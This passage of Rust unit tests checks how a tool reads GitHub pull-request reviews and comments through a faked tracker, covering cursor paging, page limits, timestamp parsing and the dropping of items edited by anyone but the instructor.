    fn a_floor_that_is_not_githubs_form_is_refused_before_gh_runs() {
        for floor in ["", "2026-10-04", "2026-10-04T10:30:00.5Z"] {
            let fake = FakeTracker::new();
            let error = error_with(&fake, FB_SINCE, floor);
            assert!(is_parse(&error), "{floor:?}");
            assert!(fake.calls().is_empty(), "{floor:?}");
        }
    }

    #[test]
    fn feedback_with_a_time_or_id_it_cannot_read_is_an_error_and_not_a_guess() {
        let mut no_id = pr_comment_node(21, "hi", "2026-10-04T11:00:00Z", "rawphp");
        no_id["fullDatabaseId"] = Value::Null;
        let bad_time = pr_comment_node(21, "hi", "yesterday", "rawphp");
        let not_a_number = pr_comment_node("abc", "hi", "2026-10-04T11:00:00Z", "rawphp");
        for comment in [no_id, bad_time, not_a_number] {
            let fake = FakeTracker::answering([Answer::ok(feedback_reply(
                &[],
                std::slice::from_ref(&comment),
            ))]);
            assert!(is_parse(&feedback_error(&fake)), "{comment}");
        }
        let mut no_review_id = review_node(
            11,
            "COMMENTED",
            "x",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[],
        );
        no_review_id["fullDatabaseId"] = Value::Null;
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(&[no_review_id], &[]))]);
        assert!(is_parse(&feedback_error(&fake)));
        for garbage in ["", "no", "{}"] {
            let fake = FakeTracker::answering([Answer::ok(garbage)]);
            assert!(is_parse(&feedback_error(&fake)), "{garbage}");
        }
    }

    /// 50 reviews by a stranger at 11:00 to 11:49 on the day of `FB_SINCE`; the first at 09:00
    /// with `older_first`.
    fn fifty_reviews(older_first: bool) -> Vec<Value> {
        (0..50)
            .map(|i| {
                let at = if older_first && i == 0 {
                    "2026-10-04T09:00:00Z".to_string()
                } else {
                    format!("2026-10-04T11:{}:00Z", pad(i))
                };
                review_node(100 + i, "COMMENTED", "noise", Some(&at), "stranger", &[])
            })
            .collect()
    }

    fn oldest_is_instructors(id: u64, body: &str, at: &str) -> Value {
        review_node(id, "CHANGES_REQUESTED", body, Some(at), "rawphp", &[])
    }

    #[test]
    fn the_oldest_of_the_fifty_reviews_the_query_reads_is_still_read() {
        // GitHub lists the newest 50 oldest first: the instructor's review is the first of a
        // full page. With no `totalCount` saying more exist, nothing pages back.
        let mut reviews = vec![oldest_is_instructors(
            11,
            "the oldest",
            "2026-10-04T11:00:00Z",
        )];
        reviews.extend(fifty_reviews(false).into_iter().skip(1));
        assert_eq!(reviews.len(), 50);
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(&reviews, &[]))]);
        assert_eq!(feedback_ids(&read(&fake)), vec!["review:11"]);
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn a_full_page_of_new_reviews_with_more_behind_it_is_paged_back_to_read_the_51st() {
        let older = oldest_is_instructors(11, "the 51st", "2026-10-04T10:45:00Z");
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&fifty_reviews(false), &[], 51, "c1")),
            Answer::ok(reviews_page(&[older], 51, "c0")),
        ]);
        assert_eq!(feedback_ids(&read(&fake)), vec!["review:11"]);
        assert_eq!(
            fake.calls(),
            vec![feedback_call(PR_FEEDBACK_QUERY, &[]), before_call("c1")]
        );
    }

    #[test]
    fn a_pending_oldest_review_does_not_stop_the_paging() {
        let mut pending = fifty_reviews(false);
        pending[0]["submittedAt"] = Value::Null;
        let older = oldest_is_instructors(11, "the 51st", "2026-10-04T10:45:00Z");
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&pending, &[], 51, "c1")),
            Answer::ok(reviews_page(&[older], 51, "c0")),
        ]);
        assert_eq!(feedback_ids(&read(&fake)), vec!["review:11"]);
        assert_eq!(
            fake.calls(),
            vec![feedback_call(PR_FEEDBACK_QUERY, &[]), before_call("c1")]
        );
    }

    #[test]
    fn an_unreadable_time_on_the_oldest_review_is_an_error_and_pages_no_further() {
        let mut garbled = fifty_reviews(false);
        garbled[0]["submittedAt"] = json!("yesterday");
        let fake = FakeTracker::answering([Answer::ok(paged_reply(&garbled, &[], 51, "c1"))]);
        assert!(is_parse(&feedback_error(&fake)));
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn paging_back_stops_at_a_review_at_or_before_the_starting_point() {
        let page = [
            review_node(
                10,
                "COMMENTED",
                "old",
                Some("2026-10-04T10:30:00Z"),
                "rawphp",
                &[],
            ),
            oldest_is_instructors(11, "new", "2026-10-04T10:45:00Z"),
        ];
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&fifty_reviews(false), &[], 200, "c1")),
            Answer::ok(reviews_page(&page, 200, "c0")),
        ]);
        assert_eq!(feedback_ids(&read(&fake)), vec!["review:11"]);
        assert_eq!(fake.calls().len(), 2);
    }

    #[test]
    fn paging_back_goes_on_while_the_oldest_review_read_is_still_new() {
        let page_of_new = |base: u64| -> Vec<Value> {
            (0..2)
                .map(|i| {
                    review_node(
                        base + i,
                        "COMMENTED",
                        "noise",
                        Some("2026-10-04T10:40:00Z"),
                        "stranger",
                        &[],
                    )
                })
                .collect()
        };
        let oldest = review_node(
            1,
            "COMMENTED",
            "old",
            Some("2026-10-04T09:00:00Z"),
            "stranger",
            &[],
        );
        let mut last = vec![oldest];
        last.extend(page_of_new(70));
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&fifty_reviews(false), &[], 54, "c1")),
            Answer::ok(reviews_page(&page_of_new(60), 54, "c0")),
            Answer::ok(reviews_page(&last, 54, "cx")),
        ]);
        read(&fake);
        assert_eq!(
            fake.calls(),
            vec![
                feedback_call(PR_FEEDBACK_QUERY, &[]),
                before_call("c1"),
                before_call("c0")
            ]
        );
    }

    #[test]
    fn a_failed_call_for_the_earlier_reviews_is_an_error_and_is_not_retried() {
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&fifty_reviews(false), &[], 51, "c1")),
            Answer::fail(1, "boom"),
        ]);
        let error = feedback_error(&fake);
        assert_eq!(
            error,
            TrackerError::Other {
                kind: OtherKind::Failed,
                message: format!(
                    "`{}` exited with status 1: boom",
                    command_text(&before_call("c1"))
                )
            }
        );
        assert_eq!(fake.calls().len(), 2);
    }

    #[test]
    fn reviews_from_every_page_come_back_oldest_first() {
        let newer = review_node(
            30,
            "COMMENTED",
            "newer",
            Some("2026-10-04T11:20:00Z"),
            "rawphp",
            &[],
        );
        let older_page = [
            review_node(
                10,
                "COMMENTED",
                "old",
                Some("2026-10-04T10:30:00Z"),
                "rawphp",
                &[],
            ),
            review_node(
                20,
                "COMMENTED",
                "older",
                Some("2026-10-04T10:45:00Z"),
                "rawphp",
                &[],
            ),
        ];
        let mut first = vec![newer];
        first.extend(fifty_reviews(false));
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&first, &[], 100, "c1")),
            Answer::ok(reviews_page(&older_page, 100, "c0")),
        ]);
        assert_eq!(feedback_ids(&read(&fake)), vec!["review:20", "review:30"]);
        assert_eq!(fake.calls().len(), 2);
    }

    /// Replies to the feedback query and to `pages - 1` paging calls, every page one new review
    /// by a stranger and a total no number of pages reaches, each with a cursor of its own. With
    /// `old_last` the last page is at or before the starting point.
    fn endless_reviews(pages: usize, old_last: bool) -> Vec<Answer> {
        let mut answers = vec![Answer::ok(paged_reply(
            &fifty_reviews(false),
            &[],
            1_000_000,
            "c1",
        ))];
        for i in 1..pages {
            let at = if old_last && i == pages - 1 {
                "2026-10-04T09:00:00Z"
            } else {
                "2026-10-04T10:40:00Z"
            };
            let review = review_node(1000 + i, "COMMENTED", "noise", Some(at), "stranger", &[]);
            answers.push(Answer::ok(reviews_page(
                &[review],
                1_000_000,
                &format!("c{}", i + 1),
            )));
        }
        answers
    }

    #[test]
    fn a_page_with_the_cursor_that_was_just_sent_is_an_error_after_two_calls() {
        let page = review_node(
            11,
            "COMMENTED",
            "noise",
            Some("2026-10-04T10:40:00Z"),
            "stranger",
            &[],
        );
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&fifty_reviews(false), &[], 1000, "c1")),
            Answer::ok(reviews_page(std::slice::from_ref(&page), 1000, "c1")),
            Answer::ok(reviews_page(std::slice::from_ref(&page), 1000, "c1")),
        ]);
        assert!(is_parse(&feedback_error(&fake)));
        assert_eq!(fake.calls().len(), 2);
    }

    #[test]
    fn paging_back_that_would_read_past_the_page_limit_is_an_error_after_the_limit() {
        let fake = FakeTracker::answering(endless_reviews(REVIEW_PAGE_LIMIT + 5, false));
        assert!(is_parse(&feedback_error(&fake)));
        assert_eq!(fake.calls().len(), REVIEW_PAGE_LIMIT);
    }

    #[test]
    fn paging_back_that_reaches_an_old_review_on_the_last_page_allowed_is_not_an_error() {
        let fake = FakeTracker::answering(endless_reviews(REVIEW_PAGE_LIMIT, true));
        read(&fake);
        assert_eq!(fake.calls().len(), REVIEW_PAGE_LIMIT);
    }

    #[test]
    fn a_total_equal_to_the_reviews_read_does_not_page_back() {
        let fake = FakeTracker::answering([Answer::ok(paged_reply(
            &fifty_reviews(false),
            &[],
            50,
            "c1",
        ))]);
        read(&fake);
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn an_instructor_comment_pushed_out_of_the_newest_hundred_is_read_from_the_page_before() {
        let instructors = pr_comment_node(21, "please fix", "2026-10-04T10:31:00Z", "rawphp");
        let fake = FakeTracker::answering([
            Answer::ok(comments_paged_reply(
                &hundred_new_comments(),
                101,
                Some("k1"),
            )),
            Answer::ok(comments_page(&[instructors], 101, "k0")),
        ]);
        assert_eq!(feedback_ids(&read(&fake)), vec!["pr-comment:21"]);
        assert_eq!(
            fake.calls(),
            vec![
                feedback_call(PR_FEEDBACK_QUERY, &[]),
                comments_before_call("k1")
            ]
        );
    }

    #[test]
    fn conversation_comments_page_back_only_while_the_oldest_read_is_after_the_floor() {
        let mut at_floor = hundred_new_comments();
        at_floor[0]["createdAt"] = json!(FB_SINCE);
        for reply in [
            comments_paged_reply(&at_floor, 500, Some("k1")),
            comments_paged_reply(&hundred_new_comments(), 100, Some("k1")),
        ] {
            let fake = FakeTracker::answering([Answer::ok(reply)]);
            read(&fake);
            assert_eq!(fake.calls().len(), 1);
        }
        // Past `since` but not yet at the floor, so the page before is read too.
        let older = pr_comment_node(21, "between", "2026-10-04T10:40:00Z", "rawphp");
        let fake = FakeTracker::answering([
            Answer::ok(comments_paged_reply(
                &hundred_new_comments(),
                101,
                Some("k1"),
            )),
            Answer::ok(comments_page(&[older], 101, "k0")),
        ]);
        let got = read_with(&fake, FB_SINCE, "2026-10-04T10:50:00Z");
        assert_eq!(feedback_ids(&got), vec!["pr-comment:21"]);
        assert_eq!(fake.calls().len(), 2);
    }

    #[test]
    fn an_empty_page_before_the_cursor_ends_the_conversation_comments() {
        let fake = FakeTracker::answering([
            Answer::ok(comments_paged_reply(
                &hundred_new_comments(),
                150,
                Some("k1"),
            )),
            Answer::ok(comments_page(&[], 150, "k0")),
        ]);
        assert_eq!(read(&fake), vec![]);
        assert_eq!(fake.calls().len(), 2);
    }

    #[test]
    fn conversation_comments_short_of_the_floor_with_no_way_back_are_an_error() {
        let noise = [pr_comment_node(
            7,
            "noise",
            "2026-10-04T10:40:00Z",
            "stranger",
        )];
        // No cursor for the page before.
        let fake = FakeTracker::answering([Answer::ok(comments_paged_reply(
            &hundred_new_comments(),
            101,
            None,
        ))]);
        assert!(is_parse(&feedback_error(&fake)));
        assert_eq!(fake.calls().len(), 1);
        // The cursor that was just sent, again.
        let fake = FakeTracker::answering([
            Answer::ok(comments_paged_reply(
                &hundred_new_comments(),
                1000,
                Some("k1"),
            )),
            Answer::ok(comments_page(&noise, 1000, "k1")),
        ]);
        assert!(is_parse(&feedback_error(&fake)));
        assert_eq!(fake.calls().len(), 2);
        // The pull request gone between pages.
        let fake = FakeTracker::answering([
            Answer::ok(comments_paged_reply(
                &hundred_new_comments(),
                1000,
                Some("k1"),
            )),
            Answer::ok(GONE),
        ]);
        assert!(is_parse(&feedback_error(&fake)));
        // More pages than the limit.
        let mut answers = vec![Answer::ok(comments_paged_reply(
            &hundred_new_comments(),
            1_000_000,
            Some("k1"),
        ))];
        for i in 1..COMMENT_PAGE_LIMIT + 5 {
            answers.push(Answer::ok(comments_page(
                &noise,
                1_000_000,
                &format!("k{}", i + 1),
            )));
        }
        let fake = FakeTracker::answering(answers);
        assert!(is_parse(&feedback_error(&fake)));
        assert_eq!(fake.calls().len(), COMMENT_PAGE_LIMIT);
    }

    #[test]
    fn the_page_limit_is_twenty_pages_of_a_hundred_conversation_comments() {
        assert_eq!(COMMENT_PAGE_LIMIT, 20);
        assert!(COMMENTS_BEFORE_QUERY.contains("comments(last: 100, before: $before)"));
    }

    #[test]
    fn a_full_page_whose_oldest_review_is_at_or_before_the_starting_point_does_not_page_back() {
        let fake =
            FakeTracker::answering([Answer::ok(paged_reply(&fifty_reviews(true), &[], 51, "c1"))]);
        read(&fake);
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn paging_back_stops_at_the_floor_and_still_judges_what_is_after_since() {
        let older =
            oldest_is_instructors(11, "after since, before the floor", "2026-10-04T10:45:00Z");
        let fake = FakeTracker::answering([
            Answer::ok(paged_reply(&fifty_reviews(false), &[], 1000, "c1")),
            Answer::ok(reviews_page(&[older], 1000, "c0")),
        ]);
        let got = read_with(&fake, FB_SINCE, "2026-10-04T10:50:00Z");
        assert_eq!(feedback_ids(&got), vec!["review:11"]);
        assert_eq!(
            fake.calls(),
            vec![feedback_call(PR_FEEDBACK_QUERY, &[]), before_call("c1")]
        );
    }

    #[test]
    fn a_full_page_whose_oldest_review_is_at_the_floor_does_not_page_back_and_is_judged() {
        let page = [
            oldest_is_instructors(11, "at the floor", "2026-10-04T11:00:00Z"),
            review_node(
                12,
                "COMMENTED",
                "noise",
                Some("2026-10-04T11:05:00Z"),
                "stranger",
                &[],
            ),
        ];
        let fake = FakeTracker::answering([Answer::ok(paged_reply(&page, &[], 1000, "c1"))]);
        let got = read_with(&fake, FB_SINCE, "2026-10-04T11:00:00Z");
        assert_eq!(feedback_ids(&got), vec!["review:11"]);
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn paging_back_ends_on_an_empty_page_and_fails_on_a_gone_pull_request_or_a_missing_cursor() {
        let first = paged_reply(&fifty_reviews(false), &[], 99, "c1");
        // GitHub answers `before:` the oldest cursor with an empty page: the start was reached.
        let empty = FakeTracker::answering([
            Answer::ok(first.as_str()),
            Answer::ok(reviews_page(&[], 99, "c0")),
        ]);
        read(&empty);
        assert_eq!(empty.calls().len(), 2);

        let gone = FakeTracker::answering([Answer::ok(first.as_str()), Answer::ok(GONE)]);
        assert!(is_parse(&feedback_error(&gone)));
        assert_eq!(gone.calls().len(), 2);

        let no_cursor = FakeTracker::answering([Answer::ok(
            json!({"data": {"repository": {"pullRequest": {
                "reviews": {"totalCount": 99, "nodes": fifty_reviews(false)},
                "comments": {"nodes": []},
            }}}})
            .to_string(),
        )]);
        assert!(is_parse(&feedback_error(&no_cursor)));
        assert_eq!(no_cursor.calls().len(), 1);
    }

    const EDITED_AT: &str = "2026-10-04T11:05:00Z";

    fn edit_history(total: u64, shown: &[(&str, &str)]) -> Value {
        json!({
            "totalCount": total,
            "nodes": shown
                .iter()
                .map(|(edited_at, who)| json!({"editedAt": edited_at, "editor": person(who)}))
                .collect::<Vec<_>>(),
        })
    }

    const BY_INSTRUCTOR_ONLY: [(&str, &str); 2] =
        [(EDITED_AT, "rawphp"), ("2026-10-04T11:00:00Z", "rawphp")];
    const STRANGER_THEN_INSTRUCTOR: [(&str, &str); 3] = [
        (EDITED_AT, "rawphp"),
        ("2026-10-04T11:03:00Z", "stranger"),
        ("2026-10-04T11:00:00Z", "rawphp"),
    ];
    const BY_STRANGER: [(&str, &str); 2] =
        [(EDITED_AT, "stranger"), ("2026-10-04T11:00:00Z", "rawphp")];

    /// A conversation comment by `rawphp`, last edited at 11:05 by `last_editor`, with `history`
    /// as its edits.
    fn edited_pr_comment(id: u64, last_editor: &str, history: Value) -> Value {
        let mut comment = pr_comment_node(id, "text", "2026-10-04T11:00:00Z", "rawphp");
        comment["lastEditedAt"] = json!(EDITED_AT);
        comment["editor"] = person(last_editor);
        comment["userContentEdits"] = history;
        comment
    }

    /// A review by `rawphp`, last edited at 11:05 by `last_editor`, with `history` as its edits.
    fn edited_review(id: u64, last_editor: &str, history: Value) -> Value {
        let mut review = review_node(
            id,
            "COMMENTED",
            "text",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &[],
        );
        review["lastEditedAt"] = json!(EDITED_AT);
        review["editor"] = person(last_editor);
        review["userContentEdits"] = history;
        review
    }

    /// An inline comment by `rawphp` with node id `id`, edited at 11:05. Its history is read on
    /// its own.
    fn edited_inline(body: &str, id: Option<&str>) -> Value {
        let mut node = json!({
            "body": body,
            "path": "src/a.rs",
            "line": 7,
            "originalLine": 7,
            "author": person("rawphp"),
            "lastEditedAt": EDITED_AT,
        });
        if let Some(id) = id {
            node["id"] = json!(id);
        }
        node
    }

    /// One node of GitHub's answer to the edit-history query.
    fn edit_node(id: &str, last_editor: &str, history: Value) -> Value {
        json!({
            "id": id,
            "lastEditedAt": EDITED_AT,
            "editor": person(last_editor),
            "userContentEdits": history,
        })
    }

    fn edit_nodes_reply(nodes: &[Value]) -> String {
        json!({"data": {"nodes": nodes}}).to_string()
    }

    fn review_with(at: &str, inline: &[Value]) -> Value {
        review_node(
            11,
            "CHANGES_REQUESTED",
            "please fix",
            Some(at),
            "rawphp",
            inline,
        )
    }

    #[test]
    fn an_item_edited_by_someone_who_is_not_an_instructor_is_not_feedback() {
        let by_stranger = edited_pr_comment(21, "stranger", edit_history(2, &BY_STRANGER));
        let by_instructor = edited_pr_comment(22, "rawphp", edit_history(2, &BY_INSTRUCTOR_ONLY));
        let mut by_nobody = pr_comment_node(23, "changed", "2026-10-04T11:02:00Z", "rawphp");
        by_nobody["lastEditedAt"] = json!(EDITED_AT);
        by_nobody["editor"] = Value::Null;
        by_nobody["userContentEdits"] = json!({"totalCount": 1, "nodes": []});
        let mut by_bot = edited_review(11, "rawphp", edit_history(2, &BY_INSTRUCTOR_ONLY));
        by_bot["editor"] = json!({"__typename": "Bot", "login": "rawphp"});
        let got = read_feedback(&feedback_reply(
            &[by_bot],
            &[by_stranger, by_instructor, by_nobody],
        ));
        assert_eq!(feedback_ids(&got), vec!["pr-comment:22"]);
    }

    #[test]
    fn a_strangers_edit_followed_by_an_instructors_touch_up_is_not_feedback() {
        let history = edit_history(3, &STRANGER_THEN_INSTRUCTOR);
        let got = read_feedback(&feedback_reply(
            &[edited_review(11, "rawphp", history.clone())],
            &[edited_pr_comment(21, "rawphp", history)],
        ));
        assert_eq!(got, vec![]);
    }

    #[test]
    fn an_item_whose_edits_were_all_an_instructors_is_feedback() {
        let history = edit_history(2, &BY_INSTRUCTOR_ONLY);
        let got = read_feedback(&feedback_reply(
            &[edited_review(11, "rawphp", history.clone())],
            &[edited_pr_comment(21, "rawphp", history)],
        ));
        assert_eq!(feedback_ids(&got), vec!["review:11", "pr-comment:21"]);
    }

    #[test]
    fn an_edit_history_that_is_cut_off_or_lacks_the_latest_edit_is_not_feedback() {
        // Three edits, two shown: an older one may be a stranger's.
        let cut_off = edit_history(3, &BY_INSTRUCTOR_ONLY);
        // Edited, and no history at all.
        let mut missing = edited_pr_comment(22, "rawphp", edit_history(2, &BY_INSTRUCTOR_ONLY));
        missing.as_object_mut().unwrap().remove("userContentEdits");
        // The newest entry is not the latest edit.
        let stale = edit_history(1, &[("2026-10-04T11:00:00Z", "rawphp")]);
        let got = read_feedback(&feedback_reply(
            &[edited_review(11, "rawphp", cut_off.clone())],
            &[
                edited_pr_comment(21, "rawphp", cut_off),
                missing,
                edited_pr_comment(23, "rawphp", stale),
            ],
        ));
        assert_eq!(got, vec![]);
    }

    #[test]
    fn an_inline_comment_edited_by_a_stranger_is_dropped_and_the_rest_of_the_review_stays() {
        let inline = [
            inline_node("untouched", "src/a.rs", 7, "rawphp"),
            edited_inline("by stranger", Some("C1")),
            edited_inline("stranger then touch-up", Some("C2")),
            edited_inline("own touch-up", Some("C3")),
        ];
        let fake = FakeTracker::answering([
            Answer::ok(feedback_reply(
                &[review_with("2026-10-04T11:00:00Z", &inline)],
                &[],
            )),
            Answer::ok(edit_nodes_reply(&[
                edit_node("C1", "stranger", edit_history(2, &BY_STRANGER)),
                edit_node("C2", "rawphp", edit_history(3, &STRANGER_THEN_INSTRUCTOR)),
                edit_node("C3", "rawphp", edit_history(2, &BY_INSTRUCTOR_ONLY)),
            ])),
        ]);
        let got = read(&fake);
        assert_eq!(got.len(), 1);
        assert_eq!(got[0].body, "please fix");
        let bodies: Vec<&str> = got[0].inline.iter().map(|c| c.body.as_str()).collect();
        assert_eq!(bodies, vec!["untouched", "own touch-up"]);
        assert_eq!(
            fake.calls(),
            vec![
                feedback_call(PR_FEEDBACK_QUERY, &[]),
                editor_call(&ids(&["C1", "C2", "C3"]))
            ]
        );
    }

    #[test]
    fn an_unedited_inline_comment_costs_no_second_call() {
        let inline = [inline_node("plain", "src/a.rs", 7, "rawphp")];
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(
            &[review_with("2026-10-04T11:00:00Z", &inline)],
            &[],
        ))]);
        let got = read(&fake);
        assert_eq!(got[0].inline.len(), 1);
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn an_edited_inline_comment_whose_whole_history_is_an_instructors_is_kept() {
        let inline = [edited_inline("touched up", Some("PRRC_abc"))];
        let fake = FakeTracker::answering([
            Answer::ok(feedback_reply(
                &[review_with("2026-10-04T11:00:00Z", &inline)],
                &[],
            )),
            Answer::ok(edit_nodes_reply(&[edit_node(
                "PRRC_abc",
                "rawphp",
                edit_history(2, &BY_INSTRUCTOR_ONLY),
            )])),
        ]);
        let got = read(&fake);
        assert_eq!(got[0].inline[0].body, "touched up");
        assert_eq!(
            fake.calls(),
            vec![
                feedback_call(PR_FEEDBACK_QUERY, &[]),
                editor_call(&ids(&["PRRC_abc"]))
            ]
        );
    }

    /// Reads one review whose one inline comment `PRRC_abc` was edited, with this answer to the
    /// history query.
    fn inline_kept_given(answer: &str) -> Vec<String> {
        let inline = [edited_inline("touched up", Some("PRRC_abc"))];
        let fake = FakeTracker::answering([
            Answer::ok(feedback_reply(
                &[review_with("2026-10-04T11:00:00Z", &inline)],
                &[],
            )),
            Answer::ok(answer),
        ]);
        let got = read(&fake);
        assert_eq!(got.len(), 1, "the review stays");
        got[0].inline.iter().map(|c| c.body.clone()).collect()
    }

    #[test]
    fn an_edited_inline_comment_with_a_cut_off_history_is_dropped_and_the_review_stays() {
        let answer = edit_nodes_reply(&[edit_node(
            "PRRC_abc",
            "rawphp",
            edit_history(3, &BY_INSTRUCTOR_ONLY),
        )]);
        assert_eq!(inline_kept_given(&answer), Vec::<String>::new());
    }

    #[test]
    fn an_edited_inline_comment_with_a_full_page_of_edits_is_dropped_and_the_review_stays() {
        // A hundred entries, all the instructor's, and the total says no more: a full page may
        // still hide older ones.
        let shown: Vec<(&str, &str)> = (0..100).map(|_| (EDITED_AT, "rawphp")).collect();
        let answer =
            edit_nodes_reply(&[edit_node("PRRC_abc", "rawphp", edit_history(100, &shown))]);
        assert_eq!(inline_kept_given(&answer), Vec::<String>::new());
    }

    #[test]
    fn an_edited_inline_comment_touched_by_a_bot_with_an_instructors_login_is_dropped() {
        let bot = json!({"__typename": "Bot", "login": "rawphp"});
        let rawphp = person("rawphp");
        let history = |first: &Value, second: &Value| {
            json!({
                "totalCount": 2,
                "nodes": [
                    {"editedAt": EDITED_AT, "editor": first},
                    {"editedAt": "2026-10-04T11:00:00Z", "editor": second},
                ],
            })
        };
        let last_editor_is_a_bot = json!({
            "id": "PRRC_abc",
            "lastEditedAt": EDITED_AT,
            "editor": bot,
            "userContentEdits": history(&bot, &rawphp),
        });
        assert_eq!(
            inline_kept_given(&edit_nodes_reply(&[last_editor_is_a_bot])),
            Vec::<String>::new()
        );
        // The bot is one of the earlier edits.
        let bot_in_the_history = json!({
            "id": "PRRC_abc",
            "lastEditedAt": EDITED_AT,
            "editor": rawphp,
            "userContentEdits": history(&rawphp, &bot),
        });
        assert_eq!(
            inline_kept_given(&edit_nodes_reply(&[bot_in_the_history])),
            Vec::<String>::new()
        );
    }

    #[test]
    fn a_bot_as_the_last_editor_is_dropped_though_the_newest_entry_is_a_user_of_the_same_login() {
        // The history agrees with the editor by login, but the last editor is not a person.
        let node = json!({
            "id": "PRRC_abc",
            "lastEditedAt": EDITED_AT,
            "editor": {"__typename": "Bot", "login": "rawphp"},
            "userContentEdits": edit_history(2, &BY_INSTRUCTOR_ONLY),
        });
        assert_eq!(
            inline_kept_given(&edit_nodes_reply(&[node])),
            Vec::<String>::new()
        );
    }

    #[test]
    fn an_edited_inline_comment_that_is_gone_or_has_no_id_is_dropped_and_the_review_stays() {
        let inline = [
            edited_inline("gone", Some("PRRC_gone")),
            edited_inline("no id", None),
        ];
        let fake = FakeTracker::answering([
            Answer::ok(feedback_reply(
                &[review_with("2026-10-04T11:00:00Z", &inline)],
                &[],
            )),
            Answer::ok(edit_nodes_reply(&[Value::Null])),
        ]);
        let got = read(&fake);
        assert_eq!(got.len(), 1);
        assert_eq!(got[0].inline, vec![]);
        // Only the one with an id was looked up.
        assert_eq!(
            fake.calls(),
            vec![
                feedback_call(PR_FEEDBACK_QUERY, &[]),
                editor_call(&ids(&["PRRC_gone"]))
            ]
        );
    }

    fn edited_inline_list(from: usize, n: usize) -> Vec<Value> {
        (0..n)
            .map(|k| {
                edited_inline(
                    &format!("note {}", from + k),
                    Some(&format!("E{}", from + k)),
                )
            })
            .collect()
    }

    fn whole_history_node(i: usize) -> Value {
        edit_node(
            &format!("E{i}"),
            "rawphp",
            edit_history(2, &BY_INSTRUCTOR_ONLY),
        )
    }

    #[test]
    fn the_edited_inline_comments_of_every_review_are_read_with_one_extra_call() {
        let reviews = [
            review_node(
                11,
                "COMMENTED",
                "one",
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &edited_inline_list(0, 3),
            ),
            review_node(
                12,
                "COMMENTED",
                "two",
                Some("2026-10-04T11:01:00Z"),
                "rawphp",
                &edited_inline_list(3, 2),
            ),
        ];
        let mut nodes: Vec<Value> = (0..5).map(whole_history_node).collect();
        // E1's last editor is a stranger.
        nodes[1] = edit_node("E1", "stranger", edit_history(2, &BY_STRANGER));
        // The answer comes in any order: it is matched by id, not by position.
        nodes.reverse();
        let fake = FakeTracker::answering([
            Answer::ok(feedback_reply(&reviews, &[])),
            Answer::ok(edit_nodes_reply(&nodes)),
        ]);
        let got = read(&fake);
        assert_eq!(got.len(), 2);
        let bodies =
            |at: usize| -> Vec<&str> { got[at].inline.iter().map(|c| c.body.as_str()).collect() };
        assert_eq!(bodies(0), vec!["note 0", "note 2"]);
        assert_eq!(bodies(1), vec!["note 3", "note 4"]);
        assert_eq!(
            fake.calls(),
            vec![
                feedback_call(PR_FEEDBACK_QUERY, &[]),
                editor_call(&ids(&["E0", "E1", "E2", "E3", "E4"]))
            ]
        );
    }

    #[test]
    fn a_hundred_and_one_edited_inline_comments_are_read_with_two_extra_calls() {
        let review = review_node(
            11,
            "COMMENTED",
            "many",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &edited_inline_list(0, 101),
        );
        let fake = FakeTracker::answering([
            Answer::ok(feedback_reply(&[review], &[])),
            Answer::ok(edit_nodes_reply(
                &(0..100).map(whole_history_node).collect::<Vec<_>>(),
            )),
            Answer::ok(edit_nodes_reply(&[whole_history_node(100)])),
        ]);
        let got = read(&fake);
        assert_eq!(got[0].inline.len(), 101);
        let node_ids = |from: usize, to: usize| -> Vec<String> {
            (from..to).map(|i| format!("E{i}")).collect()
        };
        assert_eq!(
            fake.calls(),
            vec![
                feedback_call(PR_FEEDBACK_QUERY, &[]),
                editor_call(&node_ids(0, 100)),
                editor_call(&node_ids(100, 101))
            ]
        );
    }

    #[test]
    fn a_null_entry_or_a_missing_id_drops_only_that_comment() {
        let review = review_node(
            11,
            "COMMENTED",
            "mixed",
            Some("2026-10-04T11:00:00Z"),
            "rawphp",
            &edited_inline_list(0, 4),
        );
        // E1 is null, E2 is not in the answer at all.
        let fake = FakeTracker::answering([
            Answer::ok(feedback_reply(&[review], &[])),
            Answer::ok(edit_nodes_reply(&[
                whole_history_node(0),
                Value::Null,
                whole_history_node(3),
            ])),
        ]);
        let got = read(&fake);
        let bodies: Vec<&str> = got[0].inline.iter().map(|c| c.body.as_str()).collect();
        assert_eq!(bodies, vec!["note 0", "note 3"]);
    }

    #[test]
    fn an_edited_inline_comment_of_a_review_before_since_makes_no_extra_call() {
        let inline = [edited_inline("old", Some("PRRC_old"))];
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(
            &[review_with("2026-10-04T10:00:00Z", &inline)],
            &[],
        ))]);
        assert_eq!(read(&fake), vec![]);
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn an_edited_inline_comment_by_a_stranger_makes_no_extra_call() {
        let mut by_stranger = edited_inline("theirs", Some("PRRC_x"));
        by_stranger["author"] = person("stranger");
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(
            &[review_with("2026-10-04T11:00:00Z", &[by_stranger])],
            &[],
        ))]);
        read(&fake);
        assert_eq!(fake.calls().len(), 1);
    }

    #[test]
    fn a_failed_or_unreadable_edit_history_read_is_an_error() {
        let main = feedback_reply(
            &[review_with(
                "2026-10-04T11:00:00Z",
                &[edited_inline("touched up", Some("PRRC_abc"))],
            )],
            &[],
        );
        let failed = FakeTracker::answering([Answer::ok(main.as_str()), Answer::fail(1, "boom")]);
        let error = feedback_error(&failed);
        assert!(
            matches!(&error, TrackerError::Other { kind: OtherKind::Failed, message: m } if m.contains("exited with status 1: boom")),
            "{error}"
        );
        let garbled = FakeTracker::answering([
